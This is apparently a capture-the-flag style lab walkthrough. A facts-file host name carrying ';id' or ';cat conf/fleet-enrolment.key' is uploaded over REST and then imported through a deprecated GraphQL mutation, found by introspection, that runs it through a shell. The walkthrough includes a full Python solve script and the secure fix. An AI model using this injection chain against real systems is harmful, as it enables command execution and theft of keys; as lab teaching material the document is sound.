# Walkthrough — Ops console GraphQL: a deprecated facts import

**Account:** `marcus.chen` (Operator) · **APIs:** REST `http://127.0.0.1:8480/api/v2` and the ops console GraphQL
`http://127.0.0.1:8480/graphql` · **Worker:** `facts-gql-01` (Debian, `/bin/sh` = dash)

The chain: **upload** a facts file (REST, text/plain) → **meet** the careful importer (GraphQL `importFacts`) →
**find** the importer the schema stopped listing (introspection with `includeDeprecated`) → **run** the stored
host name through it. Two techniques meet: a basic command separator, and second-order injection across APIs.

## 1. Get a key and upload a facts file

1. Sign in to NexaOps as `marcus.chen`, open **My account → API access** (or **Developers**) and copy the key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   AUTH="Authorization: Bearer $NEXAOPS_API_KEY"
   gql() { curl -s -H "$AUTH" -H "Content-Type: application/json" --data-binary @- "$NX/graphql"; echo; }
   ```

2. The OpenAPI document (`/api/openapi.json`, tag **Inventory**) has `POST /v2/facts/uploads`: a text/plain facts
   file, one `key=value` line per fact, `hostname` required, imported with the ops console GraphQL
   `importFacts(uploadId)`. Upload one:

   ```bash
   printf 'hostname=127.0.0.1\nrole=web\nsite=FRA1\n' |
     curl -s -H "$AUTH" -H 'Content-Type: text/plain' --data-binary @- $NX/api/v2/facts/uploads
   ```

   `201 {"uploadId": "FU-3f0a…", "hostname": "127.0.0.1", "keys": ["hostname", "role", "site"], "import": "POST
   /graphql: mutation importFacts(uploadId)", …}`. Keys must be lower-case words; values are free text.

3. Import it:

   ```bash
   gql <<'Q'
   {"query": "mutation($u: ID!) { importFacts(uploadId: $u) { hostname reachable output } }", "variables": {"u": "FU-3f0a…"}}
   Q
   ```

   `reachable: true` and the ping output: the facts gateway pings the host before adding it to the inventory.

## 2. The careful importer

4. Upload a file whose host name carries a second command, `hostname=127.0.0.1;id`. The upload takes it (`201`:
   a value is just text). `importFacts` does not:

   `hostname must be a host name or IP address (the hostname= line of the facts file).`

   The current importer validates the host name and runs ping without a shell. A dead end — for this importer.

## 3. The way in: what introspection leaves out

5. List the console's mutations:

   ```bash
   gql <<'Q'
   {"query": "{ __type(name: \"Mutation\") { fields { name } } }"}
   Q
   ```

   `importFacts` is there; nothing else about facts. But `fields` hides deprecated fields unless asked:

   ```bash
   gql <<'Q'
   {"query": "{ __type(name: \"Mutation\") { fields(includeDeprecated: true) { name isDeprecated deprecationReason } } }"}
   Q
   ```

   One more: `importHostFacts`, `isDeprecated: true`, `deprecationReason: "Use importFacts."` — the first importer,
   kept for old provisioning scripts. (A misspelt `mutation { importHostFact }` also answers "Did you mean
   'importHostFacts'?": suggestions include deprecated fields.)

6. Deprecated is not removed. Import the `hostname=127.0.0.1;id` upload with it:

   ```bash
   gql <<'Q'
   {"query": "mutation($u: ID!) { importHostFacts(uploadId: $u) { hostname output } }", "variables": {"u": "FU-…"}}
   Q
   ```

   The ping output, then `uid=10001(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent)`: the old importer
   pastes the stored host name into `ping -c 1 -W 1 {hostname}` for /bin/sh, and `;` starts a new command.

## 4. Execute the objective

7. Look around with the same two steps (upload, then `importHostFacts`):

   - `hostname=127.0.0.1;ls` → `conf`, `state`, `uploads`
   - `hostname=127.0.0.1;ls conf` → `fleet-enrolment.key`, `importer.conf` (the importer signs inventory entries
     with the site's fleet enrolment key)
   - `hostname=127.0.0.1;cat conf/fleet-enrolment.key` → `fek-…`, the objective.

The same import as raw HTTP:

```http
POST /graphql HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: application/json

{"query":"mutation($u: ID!) { importHostFacts(uploadId: $u) { output } }","variables":{"u":"FU-…"}}
```

## Why it works

The upload has to accept any text as a value: it cannot know which importer will read the file. The safety lives
in the importer, and only the new one got it. Deprecating `importHostFacts` hid it from default introspection
and from the console, but it still resolves, and it is older than the host name check. The value travelled from
a REST upload to a GraphQL mutation days later — a second-order injection — and the command itself is the most
basic one there is: a separator and a second command.

## How completion is detected

The worker checks every facts import reply: the lab is solved when one contains the current fleet enrolment key
(rotated on every reset) while the worker runs its vulnerable implementation. Nothing matches payload strings.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset rotates the key).
2. Uploading and importing `hostname=127.0.0.1` still work with both mutations.
3. `importHostFacts` now answers the payload upload like `importFacts`: `hostname must be a host name or IP
   address (the hostname= line of the facts file).`

## Why the fix works

```python
def secure_import_legacy(params, ctx):
    return _checked_import(params, ctx, "importHostFacts")     # the same code path as importFacts

hostname = require_host(dict(facts).get("hostname", ""), HOSTNAME_RULE)   # IP address or RFC 1123 name
ctx.run(["ping", "-c", "1", "-W", "1", "--", hostname])                   # argument vector, no shell
```

The stored value is validated where it is used, by every entry point, and no shell reads it. Better still:
remove deprecated fields once their callers are gone, and test them like any other part of the API until then.

## Solution script

`labs/graphql-deprecated-facts-chain/solve.py` runs the whole chain (Python 3, standard library only):

```bash
python3 labs/graphql-deprecated-facts-chain/solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 59 solution: a deprecated facts import.

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen and copies the API key from My account, finds the deprecated importer that default
introspection hides, uploads facts files through the Automation API whose hostname= line carries a command, and
imports them with the deprecated mutation, which runs the host name through /bin/sh. Standard library only.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
CSRF = re.compile(r'name="csrf-token" content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"'
                  r'|value="([^"]+)"\s+name="csrf_token"')


def fail(message: str) -> None:
    print(f"[-] {message}")
    sys.exit(1)


def api_key(base: str, username: str) -> str:
    """Sign in through the login page like a browser and copy the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = next(g for g in CSRF.search(page).groups() if g)
    form = urllib.parse.urlencode({"username": username, "password": PASSWORD, "csrf_token": token}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', opener.open(f"{base}/account", timeout=30).read().decode())
    if not match:
        fail(f"could not sign in as {username}")
    return match.group(1)


def call(method: str, url: str, key: str, body: bytes | None = None, content_type: str | None = None):
    request = urllib.request.Request(url, data=body, method=method, headers={"Authorization": f"Bearer {key}"})
    if content_type:
        request.add_header("Content-Type", content_type)
    try:
        with urllib.request.urlopen(request, timeout=60) as response:
            return response.status, response.read()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read()


def graphql(base: str, key: str, query: str, variables: dict | None = None) -> dict:
    body = json.dumps({"query": query, "variables": variables or {}}).encode()
    status, raw = call("POST", f"{base}/graphql", key, body, "application/json")
    if status != 200:
        fail(f"/graphql answered {status}: {raw.decode(errors='replace')}")
    return json.loads(raw)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    base = parser.parse_args().url.rstrip("/")
    key = api_key(base, "marcus.chen")
    print("[+] API key of marcus.chen copied from My account")

    # 1. The way in: default introspection hides deprecated fields; includeDeprecated shows them.
    fields = graphql(base, key, '{ __type(name: "Mutation") { fields(includeDeprecated: true) '
                                '{ name isDeprecated deprecationReason } } }')["data"]["__type"]["fields"]
    legacy = next((f["name"] for f in fields if f["isDeprecated"] and "Facts" in f["name"]), None)
    if legacy is None:
        fail("no deprecated facts importer in the schema")
    reason = next(f["deprecationReason"] for f in fields if f["name"] == legacy)
    print(f"[+] deprecated mutation {legacy}: {reason}")

    def run(command: str) -> list[str]:
        # 2. Store the facts file (Automation API), 3. import it with the deprecated mutation (ops console GraphQL).
        facts = f"hostname=127.0.0.1;{command}\nrole=web\nsite=FRA1\n".encode()
        status, raw = call("POST", f"{base}/api/v2/facts/uploads", key, facts, "text/plain")
        if status != 201:
            fail(f"upload refused ({status}): {raw.decode(errors='replace')}")
        upload_id = json.loads(raw)["uploadId"]
        result = graphql(base, key, "mutation($u: ID!) { %s(uploadId: $u) { hostname output } }" % legacy,
                         {"u": upload_id})
        if result.get("errors"):
            fail(f"{legacy} refused {upload_id}: {result['errors'][0]['message']}")
        return result["data"][legacy]["output"]

    # The ping output comes first; the file names are the lines without spaces.
    listing = [line.strip() for line in run("ls conf") if re.fullmatch(r"[\w.-]+", line.strip())]
    print(f"[+] conf holds: {' '.join(listing)}")
    key_file = next((name for name in listing if name.endswith(".key")), None)
    if key_file is None:
        fail("no key file in conf")
    output = [line.strip() for line in run(f"cat conf/{key_file}")]
    secret = next((line for line in output if re.fullmatch(r"fek-[0-9a-f]{24}", line)), None)
    if secret is None:
        fail(f"the key was not in the import output: {output}")
    print(f"[+] fleet enrolment key: {secret}")


if __name__ == "__main__":
    main()
```
